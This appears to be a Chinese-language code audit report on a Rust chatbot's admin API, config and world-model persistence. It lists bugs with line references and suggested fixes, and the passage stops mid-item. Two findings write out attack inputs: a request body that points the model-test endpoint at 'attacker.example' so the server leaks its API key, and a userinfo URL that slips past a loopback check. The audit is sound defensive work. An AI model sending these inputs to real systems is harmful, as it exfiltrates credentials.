# H8 —— 管理后台 / 配置 / mind 桥（分片评审）

**基线**：当前工作区 HEAD `664bcdb`（评审期间未修改任何文件；只跑了只读命令与
`cargo test -p model --lib --locked unknown`）。
**范围**：`plugins/model/src/lib.rs`、`yunxi/mind_runtime.rs`、`yunxi/peer_context.rs`、
`yunxi/world_model.rs`、`config/mod.rs` + `config/{mood,reminders,group_interjection,proactive,qq_call}.rs`、
`admin/`（`mod.rs`/`token.rs`/`auth.rs`/`config_api.rs`/`model_api.rs`/`model_profiles.rs`/
`memory_api.rs`/`annotation_api.rs`/`sticker_api.rs`/`status_api.rs`/`waiting_room_api.rs`）。

**重报口径**：凡上一轮已报、这轮读过代码确认仍在的，标题里写 `重报（仍存在，已验证）`。

---

## findings

### [critical] `Situation::restore` 仍拒绝一切终态 → `load_world` 整份失败 → 重启后全表重写清空世界，且人级擦除被下一次落盘写回 `重报（仍存在，已验证）`
- 位置：`crates/yunxi-core/src/world_model/situation.rs:159-193`（关键 `:175-187`）、`:120-154`、`:236-245`；
  `plugins/model/src/yunxi/world_model_store.rs:270-293`、`:216-228`、`:448-473`；
  `plugins/model/src/yunxi/world_model.rs:91-118`（关键 `:116`）、`:148-174`、`:574-575`
- 判据：BUG
- 证据链：
  1) `Situation::restore`（`situation.rs:175-187`）第一步是 `Self::new(...)?`；`new` 在
     `:149` 把 `ended_at` 硬编码成 `None`，然后在 `:152` 立刻 `situation.validate()?`。
  2) `validate()` 的终态判据在 `:236-240`：`state.is_terminal() && ended_at.is_none()` → `Err`。
     `SituationState::is_terminal()` = `Completed | Failed | Expired`（`:53-55`）。
     也就是说"重建一条已终结情境"这条路径**从设计上仍然不可能成功**（上一轮 C1 描述的形态一字未改；
     `restore` 里 `:188-191` 才赋 `ended_at`/`version`，永远走不到）。
  3) 终态行的来源是现实路径：`world_model.rs:574-575` 对 `SituationKind::FutureEvent` 调
     `expire_stale_situations(.., 24h, ..)`；`Situation::expire`（`situation.rs:395-412`）置
     `Expired` + `ended_at = Some(now)`。`save_world`（`world_model_store.rs:270-293`）把**全部**
     situations（含终态与 `ended_at`）写库，且它是七张表 `DELETE` + 按内存快照全量重写
     （`:216-228`）。
  4) `load_world`（`:448-473`）对每一行用 `?`（`:472`）：一行终态即整份 `load_world` 返回 `Err`。
  5) `restore_from_store`（`world_model.rs:91-118`）的 `Err` 分支（`:116`）只 `eprintln!`，
     **不清内存**——函数文档（`:87-90`）自称"三个分支都要落到 内存 == 库"，代码只做到了
     `Ok(Some)` 与 `Ok(None)` 两支。
- 触发条件：
  - **A（重启清世界）**：库里存在任意一条 `Completed/Failed/Expired` 情境（正常使用就会产生）→
    进程重启 → `load_world()` `Err` → 内存保持空 → 之后任意一次世界活动经 `with_world` 置脏
    （`world_model.rs:75-82`）→ `persistence_loop` 调 `persist_if_dirty`（`:121-133`、`:148-174`）→
    `save_world` 把七张表的全部历史删掉，只写回重启后新增的那几条。
  - **B（擦除被写回）**：`#删除我的数据` → `identity_store.rs:1042-1110` 在独立事务里删掉该人的
    world 行并 `commit` → 紧接着调 `restore_from_store()`（`:1110`）→ 因为库里还有别人的终态情境行，
    `load_world()` 又 `Err` → 内存里**仍然是被删者的那份**（还没被清）→ 下一次落盘整表重写把刚删的
    行原样写回。用户收到的回执是"已删除"（`purge_world_model_domain` 的失败只记 WARN，`:1071-1109`）。
- 后果：① 不可逆的数据损坏：世界模型七张表的历史在第一次重启后被清空；② 隐私红线：擦除对世界模型
  事实上无效（确定性复活，不需要任何竞态）。`[world_model] enabled=true, persist=true` 是 example 模板
  的配置（部署用它生成生产配置）。
- 建议修法：给 `Situation` 一个真正的 restore 语义——直接构造（或 `new_unvalidated`）后再填
  `updated_at`/`ended_at`/`version` 并 `validate()`，不要借道 `new`；`load_world` 对单行坏数据改成
  "跳过该行 + 计数 + WARN"而不是 `?` 中止整份；`restore_from_store` 的 `Err` 分支必须把内存态
  置回"未知/空"或直接返回错误让擦除路径知道对齐失败（不能只打日志）。
- 置信度：已复核（逐行读过 `situation.rs` / `world_model_store.rs` / `world_model.rs` /
  `identity_store.rs` 的调用链；未跑真库，但终态判据是纯函数，因果链不需要库）

### [high] 自我模型一次更新 +2 版本、存储只接受 +1 → 学到的局限永不落库，巩固永久静默冻结 `重报（仍存在，已验证）`
- 位置：`plugins/model/src/yunxi/mind_runtime.rs:2561-2591`（关键 `:2566-2576`、`:2587`）、
  `:3136-3149`、`:3157-3166`；`crates/yunxi-core/src/mind/self_model.rs:284-323`、`:334-366`；
  `plugins/model/src/yunxi/mind_store.rs:1159-1181`（关键 `:1172-1178`）
- 判据：BUG
- 证据链：
  1) `advance_self_model`（`mind_runtime.rs:3136-3149`）：先 `current.with_consolidated(now, weight)?`
     —— `self_model.rs:317-322` 无条件 `version + 1`；随后对每条 `learned_limitations(evidence)`
     调 `with_learned_limitation`——`self_model.rs:345-360` 在"这句还没在列表里"时**再 +1**。
  2) 落库是 `self_model.put(&consolidated, Some(current.version()))`（`mind_runtime.rs:2572-2576`），
     而 store 的版本契约是 `model.version() != expected + 1` 即报 `VersionConflict`
     （`mind_store.rs:1172-1178`）。所以"这次学了一条局限"（version = current+2 或 +3）**永远**写不进去。
  3) 失败只 `kovi::log::debug!("self model consolidation skipped")`（`mind_runtime.rs:2584-2588`）——
     debug 级、无 metrics、无 WARN。
  4) 证据源是单调的：`SelfEfficacyEvidenceCell` 用 `fetch_max`（`mind_runtime.rs:497-502`），
     阈值 `MIN_UNFINISHED_TASKS_FOR_LIMITATION = 3`（`crates/yunxi-core/src/runtime.rs:121`）。
     一旦 `unfinished_tasks`（或 `stuck_tasks`）到过 3，`learned_limitations`（`mind_runtime.rs:3157-3166`）
     此后**每次**都返回非空；而那条局限因为从未落库、永远"不在列表里"，于是每次都 +2。
- 触发条件：她的完成度统计到过 3 条未完成任务（或 3 条卡住任务）之后的下一次反思
  （`consolidate_self_model` 由 `mind_runtime.rs:2267-2268` 在 `should_create_episode` 时调用）。
- 后果：自我模型版本永久停在旧值：traits/values 的巩固与"学到的局限"**从此再也不生效**，
  而且只有 debug 日志。属"静默停摆"类。
- 建议修法：把"版本一次只 +1"收口到一处——要么 `with_learned_limitation` 只在最终一次提交时
  统一 bump，要么 `put` 传 `Some(consolidated_version - 1)`，并把这个分支从 debug 提到 WARN +
  metric。
- 置信度：已复核

### [high] 相处结论在 `drop(barrier)` 之后写库（模型调用最长 25s）→ 擦除提交后被删者的结论被重新写回 `重报（仍存在，已验证）`
- 位置：`plugins/model/src/yunxi/mind_runtime.rs:2276`、`:2278-2292`、`:2492-2496`、`:2517-2555`、
  `:3564-3597`；屏障实现 `:1579-1629`（对照 `:1631-1640`）；超时常量 `:67`
- 判据：BUG
- 证据链：
  1) `reflect` 在 `mind_runtime.rs:2276` 显式 `drop(barrier)`（理由："立场形成要调模型，不能攥着
     barrier 的读锁"，`:2273-2275`），随后 `:2282` 调 `form_stances`。
  2) `form_stances` 里唯一的输出通道是 `persist_relation_notes`（`:2494-2496`），它写
     `relation_note_store.upsert_notes`（`:2537`），**全程不再取 barrier、也不比较 erasure epoch**。
     对照：同文件的 `persist_candidates` 在写库前明确检查
     `barrier.epoch != pending.erasure_epoch || barrier.blocks_origin(..)`（`:1631-1640`），
     说明"这个检查应当存在"是项目自己的口径，`form_stances` 这一路漏了。
  3) 屏障的生命周期：`begin_erasure` 取 `barrier.write()` 加标记（`:1579-1585`），
     `finish_erasure` 在 guard 析构时 `remove`（`:1620-1629`）——**擦除完成后 `blocks_scope` 又返回
     false**，所以即使事后补一次检查也无法拦下这一笔。
  4) 模型调用窗口很长：`STANCE_MODEL_TIMEOUT = 25s`（`:67`），期间擦除可以完整跑完。
  5) 结论的落点就是被擦者的作用域：`relation_note_drafts(&candidates, input.scope, ..)`
     （`:3564-3575`），私聊反思的 scope 是 `MindScope::Person`（`observe_event` `:922-930`）。
- 触发条件：私聊深度反思进入 `form_stances`（模型调用中）→ 用户/管理员在同一个 25s 窗口内完成
  `#删除我的数据`（含 `mind` 侧 `begin_erasure`/`finish_erasure` 与 PG 擦除）。
- 后果：擦除回执报成功，但"她对这个人的相处结论"（由该人的消息与称呼派生）在其作用域里被重新
  插入，`yunxi_relation_notes` 仍留有指向已删 person 的行。
- 建议修法：把 relation note 的写入收进与 `persist_candidates` 同一道 epoch/barrier 检查里
  （写库前重新取读锁并比较 `erasure_epoch`），或在 `form_stances` 返回后由一个持锁的收尾函数统一落库。
- 置信度：已复核（屏障与写入路径都读过；未实跑时序）

### [high] `POST /api/model/test` 可把配置里的 provider 密钥转发到任意 URL（SSRF + 密钥外泄） `重报（仍存在，已验证）`
- 位置：`plugins/model/src/admin/model_api.rs:281-312`、`:138-161`、`:328-383`（关键 `:364-372`）、`:386-413`
- 判据：BUG
- 证据链：
  1) `test` 用 `settings_from_request`（`:283` → `:138-196`）从**请求体**取 `url`/`wire_api`/`model_name`/
     `requires_auth`（`:159-176`）；`profile_id` 分支直接使用档案里存的明文 key（`:141-144`）。
  2) 请求没带 key 时**回退到配置里的真实密钥**：`:284-288`
     `config::get().server_config().resolved_api_key()`。
  3) `probe`（`:329-383`）对该 URL 发 `POST` 并 `bearer_auth(key)`（`:364-372`）；没有任何协议白名单、
     主机白名单，也没有 `image_security.rs` 那套"解析 + 私网/回环拦截"（对比
     `plugins/model/src/image_security.rs`）。只做了两件缓解：不跟随 3xx（`:361`）与错误正文抹密钥
     （`:408`、`:416-422`）——但密钥此时已经发出去了。
  4) 响应体最多 4KB 会被回读并回显（`:386-413`），所以同一个接口还兼作内网 GET/POST 探测。
- 触发条件：任何**有效后台会话**（Cookie 或 `Authorization: Bearer`）发
  `{"url":"http://attacker.example/v1","model_name":"x","requires_auth":true}`（不带 `api_key`）。
- 后果：无需读到密钥即可把它送出去（后台其余接口从不回显密钥，这就是唯一的外泄通道）；
  顺带获得内网 SSRF 与响应回读。默认只监听回环 + 需要会话是缓解，`admin.allow_non_loopback` 放开后
  影响放大。
- 建议修法：复用 `image_security` 的解析/钉死/私网拦截；只在目标 host 与当前生效配置一致时才允许
  回退使用配置密钥；`profile_id` 分支同样要限制目标 host。
- 置信度：已复核

### [medium] `admin.session_ttl_secs` 仍无上界 → 登录路径 `Instant + Duration` 溢出 panic，且 panic 时持有 `Sessions` 的 std Mutex（毒化后登录永久失败） `重报（仍存在，已验证）`
- 位置：`plugins/model/src/config/admin.rs:114-116`；`plugins/model/src/admin/auth.rs:101-108`、`:115-126`（关键 `:124`）、`:128-145`（关键 `:136`）
- 判据：BUG
- 证据链：
  1) 校验只有下界：`config/admin.rs:115` `self.session_ttl_secs >= 300`，没有上界；`u64` 字段，
     TOML 合法大整数（如 `18446744073709551615`）通过校验。
  2) `Sessions::new` 把它变成 `Duration::from_secs(ttl_secs)`（`auth.rs:103-108`，本身不溢出）。
  3) `create()` 在**持有 `self.inner` 这把 std `Mutex` 的情况下**执行 `now + self.ttl`（`:124`），
     `touch()` 同样（`:136`）。`Instant + Duration` 溢出会 panic。
  4) 后续所有会话操作都是 `self.inner.lock().ok()?`（`:116`、`:130`）：panic 毒化这把锁之后
     `create()` 恒返回 `None` → 登录永远失败，只能改文件 + 重启恢复。
- 触发条件：运维在后台（或直接编辑配置）把 `admin.session_ttl_secs` 设成接近 `u64::MAX`，
  然后重启（`admin` 在 `RESTART_SECTIONS` 里，`admin/config_api.rs:61-67`，所以需要重启生效）→
  第一次 `POST /api/login`。
- 后果：后台登录入口整体不可用（进程仍活着），且错误现场只有一条 panic 栈。
- 建议修法：`validate` 加上界（例如 ≤ 30 天），并把 `now + ttl` 改成 `checked_add` 后降级到
  一个安全上限。
- 置信度：已复核

### [medium] 首次生成的 admin Token 仍明文 `println!` 到 stdout（落 journald） `重报（仍存在，已验证）`
- 位置：`plugins/model/src/admin/token.rs:67-79`（关键 `:72`）；调用链 `plugins/model/src/admin/mod.rs:263` → `plugins/model/src/lib.rs:1172`
- 判据：BUG
- 证据链：
  1) 只有在"配置里没有 token、`admin.token_env` 环境变量为空、`.yunxi-admin-token` 不存在"时才会走到
     `:67-78` 这一支；此时 `println!("│   {token}")`（`:72`）把完整 token 写进 stdout。
  2) `admin/mod.rs:315-319` 事后只打印"登录 Token 见 <路径>"——说明"不要打印 token 本身"这个口径
     已经存在，只是**同一次启动里 token.rs 的横幅仍然打了**。
  3) 该 token 能登录后台（改全部配置、读全部记忆），落盘文件是 0600 但 stdout 那份会进 journald /
     日志转发 / `docker logs`。
- 触发条件：新部署（或运行时目录被清）后首次启动且未提供 `YUNXI_ADMIN_TOKEN`。
- 后果：具备读日志权限（或日志被转发/采集）的人拿到后台的完整控制权。
- 建议修法：删掉 `:70-77` 的横幅，只保留"已生成并写入 <路径>（600）"；或改成只打印前 4 位。
- 置信度：已复核

### [medium] `tools.mcp_servers[].env` 里的密钥在配置接口明文回显（打码清单算出来了但打不进去） `重报（仍存在，已验证）`
- 位置：`plugins/model/src/admin/config_api.rs:811-836`（关键 `:823-825`）、`:706-713`（`item_at_toml_path` 用 `as_table_like_mut`）、`:231-246`、`:287`、`:466`；对照 `:875-891`；`plugins/model/src/admin/config_docs.json` 的 `fields`
- 判据：BUG
- 证据链：
  1) `values` 视图走 `mask_typed` → `discover_secret_paths` → `collect_secret_paths`，而
     `collect_secret_paths` 第一行就是 `let Value::Object(map) = value else { return }`（`:823-825`）：
     遇到**数组**直接返回，`tools.mcp_servers` 整棵子树永不参与扫描。
     明文清单里 `tools.mcp_servers[].env` 也**没有** `secret: true`（实测列出全部 secret 字段：
     `admin.token`、`qq_call.pulse_cookie`、`server_config.actor_authorization`、`server_config.api_key`）。
  2) `raw` 视图走 `mask_raw_secrets`（`:287`、`:728-750`），路径来自 `mask_generic`（`:242`）。
     `mask_generic` **有**数组分支（`:800-806`）并会为 `env` 里的 `*TOKEN*` 生成形如
     `tools.mcp_servers.0.env.GITHUB_TOKEN` 的路径，但 `item_at_toml_path`（`:706-713`）只用
     `as_table_like_mut()` 逐段下钻：`toml_edit` 的 `ArrayOfTables`/`Array` 都不是 table-like，
     第一段之后的数字下标必然返回 `None` → 该路径被跳过。同文件 `collect_paths`（`:875-891`）
     对 `Item::ArrayOfTables` 专门写了分支，正说明作者知道这个 API 的边界。
  3) `bot.conf.toml:320` / `bot.conf.example.toml:515` 里 `mcp_servers = []`；启用 MCP 时按
     `[[tools.mcp_servers]]` 写（`config/tools.rs:37-56` 的 `env: BTreeMap<String,String>`，
     注释写明"仅为这个 MCP 子进程提供的环境变量"）。
- 触发条件：`[[tools.mcp_servers]]` 配了 `env = { SOME_API_KEY = "..." }`，然后打开配置页
  （`GET /api/config/file/bot.conf.toml`）或保存一次（`POST /api/config/patch` 的响应也带 `raw`/`values`）。
- 后果：密钥以明文进入浏览器（devtools、截图、缓存、任何日志代理），与该项目"密钥只进不出"的
  明文口径直接冲突；同时它是唯一一处**算出了打码路径却静默失效**的地方（不是"没打算打码"）。
- 建议修法：在 `collect_secret_paths` 补 `Value::Array` 分支；`item_at_toml_path` 支持数组下标
  （`Item::ArrayOfTables` 取第 N 个表、`Item::Value(Array)` 取第 N 项），或干脆把 `env` 标成 secret 字段。
- 置信度：已复核（`values` 一路是确定的；`raw` 一路依赖 `as_table_like_mut` 对数组返回 `None`，
  由同文件 `collect_paths` 的对照分支佐证，未跑 toml_edit）

### [medium] 配置保存全程无锁 + 原子写临时文件名只用 pid → 并发保存互踩、内存与磁盘分叉、双方都报 `ok:true` `重报（仍存在，已验证）`
- 位置：`plugins/model/src/admin/config_api.rs:1108-1122`（关键 `:1109`）、`:1142-1155`（关键 `:1143`）、
  `:403-480`（`apply_changes`）、`:303-350`（`write_raw`）、`:516-552`（`restore_backup`）；
  另一个入口 `plugins/model/src/admin/model_api.rs:217`
- 判据：BUG
- 证据链：
  1) 临时文件名是 `format!("{}.tmp.{}", path.display(), std::process::id())`：**同进程内所有并发写
     同一文件的人共用同一个临时路径**（`:1109`、`:1143`）。两次 `fs::write` 交叉写同一文件 → 内容互相
     覆盖/交错，然后各自 `rename`。
  2) 三个写入路径的序列是"读文件 → 算候选 → 校验 → 备份 → 写 → `install`"（`:322-334`、`:414-439`、
     `:526-535`），**全程没有互斥**（`grep` 该文件无 `static`/`Mutex`/锁）。`model_api::apply`
     （`model_api.rs:216-217`）与配置页会同时走这条链。
  3) 后果在两处同时成立：`rename` 先完成的那次会把临时文件移走，后一次的 `rename` 命中
     `ENOENT` 并返回 500——而文件其实已经被写过（`:1115-1121`）；以及 A 校验得到快照 S_A、B 写完 S_B
     并 `install(S_B)` 之后，A 再 `install(S_A)` → 内存配置 ≠ 磁盘文件，且 A 的改动在磁盘上丢了。
- 触发条件：两个并发的 `POST /api/config/patch`（或 patch 与 `POST /api/model/apply`）指向同一个受管文件。
- 后果：静默丢改动（两个响应都 `ok:true`）、偶发 500、内存与文件长期分叉（下一步热重载才会纠正）；
  最坏情况是一份半截/串味的配置落盘。
- 建议修法：在 `config_api` 里用一把进程级 `tokio::sync::Mutex` 串行化"读-改-写-校验-落盘-install"，
  并把临时文件名加上随机后缀（`tmp.<pid>.<uuid>`）。
- 置信度：已复核（无锁与 pid 命名都是读码确认；未实跑并发）

### [medium] `memory.summary_max_chars` 只有下界 + 摘要写入绕过所有校验 → 配大一次就让该作用域的召回永久失败 `重报（仍存在，已验证）`
- 位置：`plugins/model/src/config/memory.rs:323-325`；`plugins/model/src/yunxi/peer_context.rs:385-397`、`:403-424`；
  `plugins/model/src/yunxi/memory_store.rs:44-57`、`:803-870`（关键 `:847-870`）、`:623`；
  `crates/yunxi-core/src/memory.rs:10-11`、`:649-666`
- 判据：BUG
- 证据链：
  1) 校验只有下界：`memory.rs:323-325` `if self.summary_max_chars < 100 { ... }`，没有上界。
  2) `update_summary`（`peer_context.rs:388-397`）只查非空，落库走 `upsert_singular`（`:403-424`）——
     一条**裸 SQL `INSERT ... ON CONFLICT (id) DO UPDATE`**，既不过 `MemoryDraft`（因此不过
     `validate_content`），也不取 `lock_memory_maintenance`、不校验 owner。对照正常的
     `PostgresMemoryStore::remember`（`memory_store.rs:873-883`）三样都做了。
  3) 表的 CHECK 只限**字节数**：`memory_store.rs:49` `octet_length(content) BETWEEN 1 AND
     {MAX_MEMORY_CONTENT_BYTES}`，而 `MAX_MEMORY_CONTENT_BYTES = 8192`（core `memory.rs:10`）、
     `MAX_MEMORY_CONTENT_CHARS = 4096`（`:11`）。5000～8192 个 ASCII 字符的行能写进库。
  4) 读侧 `core_memory_from_row` 用 `MemoryDraft::new(...)` 重建（`memory_store.rs:847-862`）→
     `validate_content` 因 `chars > 4096` 报错（core `memory.rs:660-666`）→ 召回查询在
     `memory_store.rs:623` 处 `.collect::<Result<Vec<_>, _>>()?` **整批失败**。
  5) 摘要文本由 `summarize_conversation` 按 `summary_max_chars` 截断（`model/utils.rs:2235`），
     所以配多大就会写出多大的行；调用点 `model/utils.rs:2115` 只把错误打成 `[ERROR]`。
- 触发条件：把 `memory.summary_max_chars` 配成 4097～8192（合法，后台也能改），之后任一私聊/群会话
  触发一次对话压缩且模型输出够长（ASCII 为主时）。
- 后果：该作用域（那个人/那个群）**此后每一次记忆召回都返回 Err**，而调用方普遍
  `.unwrap_or_default()` → 她"什么都想不起来"，且没有任何日志指向根因。
- 建议修法：`summary_max_chars` 加上界（≤ 4096，或按字节收紧到 8192/3）；`upsert_singular` 改成走
  `MemoryDraft` + `remember`（或至少套一层 `validate_content`）。
- 置信度：已复核（逐链读过；未在真库里写这条超长行）

### [medium] 回环校验仍可被 URL userinfo 绕过："只允许回环"的承诺不成立 `重报（仍存在，已验证）`
- 位置：`plugins/model/src/config/qq_call.rs:670-686`（关键 `:683`）；同形两份 `plugins/model/src/config/qq_voice.rs:115-130`、`plugins/model/src/config/qq_sing.rs:86-101`
- 判据：BUG
- 证据链：
  1) 取 host 的方式是 `authority.split(':').next()`（`qq_call.rs:683`）：对
     `http://127.0.0.1:6110@evil.example/x`，`authority` = `127.0.0.1:6110@evil.example`，
     取到 `127.0.0.1` → `matches!(host, "127.0.0.1" | "localhost" | "::1")` 通过（`:685`）。
  2) 真实连接目标是 `evil.example`（userinfo 之后才是 host）。
  3) `docs/qq-call.md` 把这条写成安全边界。
- 触发条件：配置里写一个带 userinfo 的 URL（例如复制粘贴被篡改的安装文档/示例）。
- 后果：桥的 Bearer token、合成语音、歌词会被明文发到该 URL 指向的主机；这是**配置期**才能注入
  （不是外部消息可触发），所以严重度低于 SSRF 那条，但"必须是回环"这条承诺是假的。
- 建议修法：用 `url::Url::parse` + `url.host()` 判定，并显式拒绝带 userinfo（或 `@`）的 authority；
  三份拷贝收敛成一处。
- 置信度：已复核

### [medium] 已废弃的 `[executive.*]` 段在启动时被容忍、在后台保存时被 400 拒收（同一份配置两套口径）
- 位置：`plugins/model/src/config/mod.rs:1070-1095`（启动容忍的钉子）、`:378-389`、`:468-490`；
  `plugins/model/src/admin/config_api.rs:624-636`；`plugins/model/src/config/executive.rs:7-16`
- 判据：BUG
- 证据链：
  1) 启动路径只 `[WARN]`，注释明确写"老配置里可能留着已废弃的键，拒绝启动会让升级变得危险"
     （`config/mod.rs:378-384`）。
  2) 但保存路径把未知键**直接 400**（`config_api.rs:624-636`，判据是 `unknown_keys_in_source` 的
     往返比较）。
  3) 仓库自己的测试承认这类键在存量部署里存在：`config/mod.rs:1070-1075` 的注释是
     "Existing deployments still carry the now-removed Executive sections (… CandidateEvaluator,
     ReflectionController, GoalArbitrator and SelfConsistencyMonitor, were removed)"，
     用例输入含 `[executive.priority] aging_enabled`、`[executive.consistency] severe_threshold`、
     `[executive.candidate] max_candidates`、`[executive.reflection] deep_budget_per_day`。
  4) 当前结构体只有 `conflict / confidence / attention_budget / plan / expectation / decision_record`
     （`executive.rs:7-16`）——上面四个段确实都不在结构里，所以往返判据一定把它们报成未知。
- 触发条件：任何存量部署的 `bot.conf.toml`（或覆盖配置）仍带这四个段之一时，管理员在后台保存
  **任何**字段（`POST /api/config/patch` / 整文件保存 / 恢复备份）都会得到 400，提示"有不被识别的配置键"。
- 后果：升级后后台配置页完全不可写，只能上服务器手改文件；而启动日志对同一份文件一个字都不说，
  运维拿不到"要先删这四行"的线索。与 AGENTS.md 第 3 条描述的现象同源，但方向相反
  （残留键不是"被静默忽略"，而是"整页写不动"）。
- 建议修法：给"结构里已明确废弃但仍容忍"的键一张显式白名单（加载与保存共用），或把 400 改成
  "保存成功 + 明确列出这些键已被忽略"，让两条路径的口径一致。
- 置信度：已复核（工具链实测：`repository_configs_have_no_unknown_keys` 通过，说明**仓库跟踪的**
  `bot.conf.toml`/`bot.conf.example.toml` 里现在没有这类键——即"现在就会 400"的键在仓库配置里为 0，
  但存量部署上只要留着这四段就会命中）

### [low] `reflection_input` 每个 scope 仍白读一次完整上下文（inbound 路径那条已修，这条没修）
- 位置：`plugins/model/src/yunxi/mind_runtime.rs:2060` + `:2061-2062`（→ `:1079` 的 `load_v1_context`）
- 判据：BUG
- 证据链：`reflection_input` 先 `let context = self.load_v1_context(scope, "").await`（`:2060`，
  内含 `memory.recall` + open_loops.list + goals.list 三次读），紧接着调
  `self.refresh_agenda_for_scopes(&[scope], "", now, ..)`（`:2061-2062`），而后者在 `:1079`
  对同一个 scope 再调一次 `load_v1_context` —— 同样的三份数据读两遍，第一份只用了
  `context.degraded` 之外的部分。
- 触发条件：每次反思（`ReflectionTrigger::Idle`/`Maintenance`）每个 scope。
- 后果：后台路径上每个 scope 多 3 次 DB 往返；不进 Core 的入站预算，所以只是浪费（`memory.recall`
  会开事务 + 取共享锁，在池只有 5 条连接时是有价的）。
- 建议修法：把 `refresh_agenda_for_scopes` 加一个"已读上下文"的重载，反思路径把 `:2060` 的
  `context` 直接传进去。
- 置信度：已复核

### [low] `commit_candidates` 先摘除状态再 `spawn`（丢弃 JoinHandle）：停机/panic 时本回合的候选与冷却 fence 无声消失
- 位置：`plugins/model/src/yunxi/mind_runtime.rs:843-885`（关键 `:849-863`、`:868-884`）
- 判据：BUG
- 证据链：函数先把 `pending_candidates` 与 `outgoing_fences` 里的条目 `remove`（`:849-863`），
  再 `kovi::tokio::spawn`（`:868`）且不保留 `JoinHandle`；`persist_candidates` 失败或任务被停机取消时，
  被摘掉的那条既不在内存队列里、也没落库，`persist_candidates` 内部的 metrics（`candidates_rejected`）
  也来不及 +1（只有 `.await` 返回 `Err` 才会记，`:878-882`）。
- 触发条件：投递提交（`commit_candidates`）与进程停机/该任务 panic 相邻。
- 后果：本回合形成的立场/议程与"这条决策已用过"的冷却 fence 一起静默丢失；fence 丢失会让同一决策
  在冷却期内被重复使用（`mark_decision_used_inner` 没跑），候选丢失则是"她这轮什么都没记住"。
- 建议修法：spawn 之前不摘除（先 `clone` 出内容、成功后在同一把锁里 remove），或把
  "摘除 + 落库"放进一个可重放的队列。
- 置信度：已复核

---

## 已确认不是问题

核查过但**判定没有问题**的疑点（含位置），供父 agent 省掉重复劳动：

1. **加载期未知键只告警、不拒绝**：`config/mod.rs:385` → `:407-414`，判据是纯函数
   `unknown_keys_in_source`（`:468-490`），实现有 4 条用例覆盖（`:502-598`）。行为与 AGENTS.md 描述一致。
2. **仓库跟踪的配置现在没有会被 400 的键**：`cargo test -p model --lib --locked unknown` 实测
   `config::unknown_key_tests::repository_configs_have_no_unknown_keys` **通过**（`bot.conf.toml`
   与 `bot.conf.example.toml` 都过）。`mcp_servers = []`（`bot.conf.toml:320`）、
   `allowed_callers = []`（`bot.conf.example.toml:741`）这类**空数组**也没有被误报——`config/**`
   里没有任何 `skip_serializing_if`/`serde(alias)`（`grep` 只有 `config/mod.rs:149` 的
   `#[serde(rename = "model")]`），往返判定不会因序列化细节产生假阳性。
3. **`Option` 型合法键不再被误报**（上一轮回归）：`config/mod.rs:544-563` 两条用例钉住
   `proactive.main_admin` / `identity.owner_person_id`；`removed_memory_ttl_keys_are_reported_as_unknown`
   （`:566-575`）则确认"真删掉的键"仍会被报出来。方向是对的。
4. **保存顺序实际是"校验 → 备份 → 原子写"**：`config_api.rs:326-329`（write_raw）、`:420-433`
   （patch）、`:528-531`（restore）。比 AGENTS.md 写的"先备份 → 校验 → 原子写"更保守（校验不过时
   连备份都不会产生），落盘本身是 `tmp + rename`（`:1108-1122`），不会留半截文件。这条措辞差异不是缺陷。
5. **管理后台鉴权本身没有越权读写**：所有受保护路由都挂在 `require_session` 之后
   （`admin/mod.rs:418-468`）；`constant_time_eq` 逐字节累加、长度差以 `usize` 保留
   （`mod.rs:138-155`，`:494-503` 有用例）；空 token 永不匹配（`:127-131`、`:556-561`）；
   挑战应答一次性（`auth.rs:48-77`）；`?token=` 入口同样过失败限速与锁定
   （`auth.rs:319-355`，用例 `:456-483`）。
6. **错误响应不回显实现细节**：`ApiError::internal` 只回编号（`mod.rs:230-238`，用例 `:529-543`）；
   `model_api::scrub_secret` 抹掉 ≥8 字符的密钥（`model_api.rs:416-422`，用例
   `error_details_never_echo_the_key` `:510-518`）。密钥本身从不回显（`current_model_json`
   只给 `has_key`/`key_source`，`model_api.rs:64-87`）。
7. **`is_loopback_http_url` 之外的目录/文件名边界是严的**：标注批次名只接受 `[A-Za-z0-9._-]`
   且强制 `.jsonl`、拒绝前导点（`annotation_api.rs:71-95`，下载路径同样过它 `:1024-1026`）；
   素材读写删走 `validated_file_path`（`sticker_library.rs:299-313`，拒绝分隔符/`..`/隐藏文件）。
   没有目录穿越面。
8. **`docs/known-issues-log-review-2026-09-15.md` 第一节记的"白读"确实已修**：`observe_event`
   现在每个 scope 只调一次 memory——`resolve_answered_state` 改走轻量
   `load_v1_open_loops`（`mind_runtime.rs:998-1022`，调用点 `:1924`），只有
   `refresh_agenda_for_scopes`（`:1079`）还走完整 `load_v1_context`。`scope_owners`
   （`:978-996`）保证两条路映射一致。（残留的重复读在**反思**路径，已单列为 low。）
9. **`config/mood.rs`、`config/reminders.rs` 无问题**：前者时间量全 >0 且
   `cache_retention >= cache_ttl`（`:29-43`）；后者每个旋钮都有上下界、时区走 `chrono_tz` 解析、
   `max_task_output_chars` 有 500..8000 下界（`:83-137`）。两个文件里 0 个 `unwrap/expect/panic`。
10. **`qq_call` 的旋钮校验很完整**：`min_utterance ≤ max_utterance`、`min_speech ≤ min_utterance`、
    各硬上限常量（`MAX_CLAIM_RETRY_ROUNDS`/`MAX_IDLE_PROMPTS`/`MAX_MONOLOGUE_CHUNKS`）都在
    `validate` 里接上了（`qq_call.rs:505-595`）；`caller_allowlist_enabled` 与路径的**组合**
    校验（留空合法、开了必须给路径，`:555-564`）也已与消费方对齐。
11. **`group_interjection` 的 NaN 阈值**（`:347-352` 用 `< 0.0 || > 1.0`）：`nan` 确实能通过
    TOML + 校验，但方向保守（比较恒 false → 没人被当成熟人），且后台表单（JSON）写不出 `nan`，
    只能手改文件。上一轮已记为 low，这里只做确认，不重复计数。
12. **管理后台 token/密钥落盘权限**：`.yunxi-admin-token` 创建即 0600（`token.rs:86-101`，已知
    "对已存在文件不生效"上一轮已记 low）；覆盖配置与档案走强制 0600 的
    `write_atomically_private`（`config_api.rs:1142-1155`、`model_profiles.rs:250-256`），
    启动时还会把历史宽权限收紧（`config_api.rs:1170-1189`，由 `admin/mod.rs:301-304` 调用）。
13. **启动期 `panic!`**（`lib.rs:489-526`、`:553`、`:559`、`:1178`）与 `admin::spawn` 不等 bind
    完成（`lib.rs:1172-1179`，`admin/mod.rs:306-330`）：均属上一轮已记录条目（#32 与 §13.4-4），
    本轮只确认形态未变，不重复上报。
14. **`world_model.rs:788`/`:1113` 的 `.expect("bounded outcome")` 与 `:1165`/`:1231` 的
    `batch.results()[0]`**：概率来自固定字面量分支（交付侧 `:1090-1114`、工具侧 `:760-788`），
